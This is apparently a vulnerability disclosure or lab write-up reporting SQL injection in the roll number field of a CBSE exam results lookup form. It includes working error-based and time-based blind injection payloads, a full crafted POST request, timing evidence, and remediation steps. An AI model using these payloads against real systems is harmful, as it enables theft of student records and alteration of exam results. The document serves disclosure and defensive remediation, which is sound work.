## Title
DigiLocker (CBSE Results) - Error-Based and Time-Based Blind SQL Injection in Roll Number (`roll_no` POST Parameter)

## Description
**Affected URL:** https://inventory.pwnedbox.site/index.php

A SQL Injection vulnerability exists in the `roll_no` POST parameter of the **Central Board of Secondary Education — Examination 2026 Results** lookup form on `inventory.pwnedbox.site`. When a student submits examination lookup details (`roll_no`, `class`, `admit_card_id`, `school_no`, `mother_name`), the application concatenates the `roll_no` parameter directly into a MariaDB `SELECT` query inside `/opt/lampp/htdocs/subdomains/inventory/index.php` (line `187`) without parameterization or input sanitization. Appending a single quote (`12462364'`) triggers an uncaught `mysqli_sql_exception` syntax error revealing the full filesystem path and query structure, and injecting a time-based blind SQL injection payload (`12462364'XOR(94102*if(now()=sysdate(),sleep(10),0))XOR'Z`) confirms arbitrary SQL execution by delaying the server response by `10,245` milliseconds (`~10.2` seconds).

## Steps to Reproduce
1. Navigate to `https://inventory.pwnedbox.site/`, enter `12462364'` in the **Roll Number** field along with values for **Admit Card ID**, **School Number**, and **Mother's Name**, check the terms agreement box, and click **Submit**.
2. Observe the uncaught MariaDB syntax error (`mysqli_sql_exception`) returned at `https://inventory.pwnedbox.site/index.php`, exposing `/opt/lampp/htdocs/subdomains/inventory/index.php` on line `187`.
3. Capture the `POST /index.php` request in Burp Suite Repeater and replace the `roll_no` parameter value with a time-based blind SQL injection payload: `roll_no=12462364'XOR(94102%2aif(now()%3dsysdate(),sleep(10),0))XOR'Z&class=XII&admit_card_id=ADFWF%27&school_no=45747%27&mother_name=ofijh%27&terms=on`.
4. Send the modified request and observe in the bottom-right status bar of Burp Repeater that the server response takes `10,245 millis` (`cfOrigin;dur=10231` ms) to return, confirming arbitrary SQL execution on the database server.

## POC (Proof of Concept)
**Target Endpoint:** `https://inventory.pwnedbox.site/index.php`

**Error-Based Trigger Input (`roll_no` parameter):**
```text
12462364'
```

**Error Output:**
```text
Fatal error: Uncaught mysqli_sql_exception: You have an error in your SQL syntax; check the manual that corresponds to your MariaDB server version for the right syntax to use near '12462364''' at line 1 in /opt/lampp/htdocs/subdomains/inventory/index.php:187 Stack trace: #0 /opt/lampp/htdocs/subdomains/inventory/index.php(187): mysqli_query(Object(mysqli), 'SELECT * FROM c...') #1 {main} thrown in /opt/lampp/htdocs/subdomains/inventory/index.php on line 187
```

**Time-Based Blind SQLi HTTP Request:**
```http
POST /index.php HTTP/2
Host: inventory.pwnedbox.site
Cookie: PHPSESSID=15b08a11c31e73d0albclabeed8046ab
Content-Type: application/x-www-form-urlencoded
Content-Length: 151

roll_no=12462364'XOR(94102%2aif(now()%3dsysdate(),sleep(10),0))XOR'Z&class=XII&admit_card_id=ADFWF%27&school_no=45747%27&mother_name=ofijh%27&terms=on
```

**Response Timing Confirmation:**
```http
HTTP/2 200 OK
Server-Timing: cfCacheStatus;desc="DYNAMIC"
Server-Timing: cfEdge;dur=7,cfOrigin;dur=10231
```
*(Total response time: `10,245` milliseconds)*

**Visual Evidence:**
- DigiLocker CBSE Class XII Results lookup form (`inventory.pwnedbox.site`) submitting `12462364'` in the **Roll Number** field.
  <img width="1551" height="991" alt="image" src="https://github.com/user-attachments/assets/4f2fbcac-bf2c-43ed-ba4a-0f5dda850635" /><br><br>

- Browser error response showing `Fatal error: Uncaught mysqli_sql_exception` with stack trace at `/opt/lampp/htdocs/subdomains/inventory/index.php:187`.
  <img width="1822" height="115" alt="image" src="https://github.com/user-attachments/assets/9e007570-c5e8-43be-a309-fa838c5d77a5" /><br><br>

- Burp Suite Repeater sending `POST /index.php` with `sleep(10)` injected into `roll_no` and recording a `10,245 millis` (`10.2s`) server delay.
  <img width="1919" height="937" alt="image" src="https://github.com/user-attachments/assets/1df8eafa-ee55-46a2-aa64-b8f54bc14c72" /><br>

## Impact
Because untrusted user input in the `roll_no` parameter (as well as adjacent lookup fields) is interpolated directly into backend SQL queries:
- **Student Record & PII Exfiltration:** Attackers can bypass admit card and mother's name verification (e.g., via tautology payloads) or use blind/error-based SQL injection to dump all student records (`75 Student Records Loaded`), examination marks, personal identifiers, and other database tables.
- **Database Integrity & Server Compromise:** Depending on database user privileges, attackers can alter student examination results or leverage file-write primitives against the web root (`/opt/lampp/htdocs/`).

## Remediation
1. **Use Prepared Statements (Parameterized Queries):** Refactor `/opt/lampp/htdocs/subdomains/inventory/index.php` (line `187`) to use `mysqli_prepare()` or PDO prepared statements with bound parameters (`mysqli_stmt_bind_param($stmt, "sssss", $roll_no,$class, $admit_card_id,$school_no, $mother_name)`) rather than concatenating `$_POST` values into the SQL string.
2. **Enforce Strict Input Validation:** Validate that `roll_no` and `school_no` match expected numeric/alphanumeric formats using strict allowlist regular expressions before executing database queries.
3. **Disable Verbose Error Reporting in Production:** Set `display_errors = Off` in `php.ini` and catch `mysqli_sql_exception` exceptions gracefully so internal file paths, line numbers, and SQL query fragments are never exposed to users.
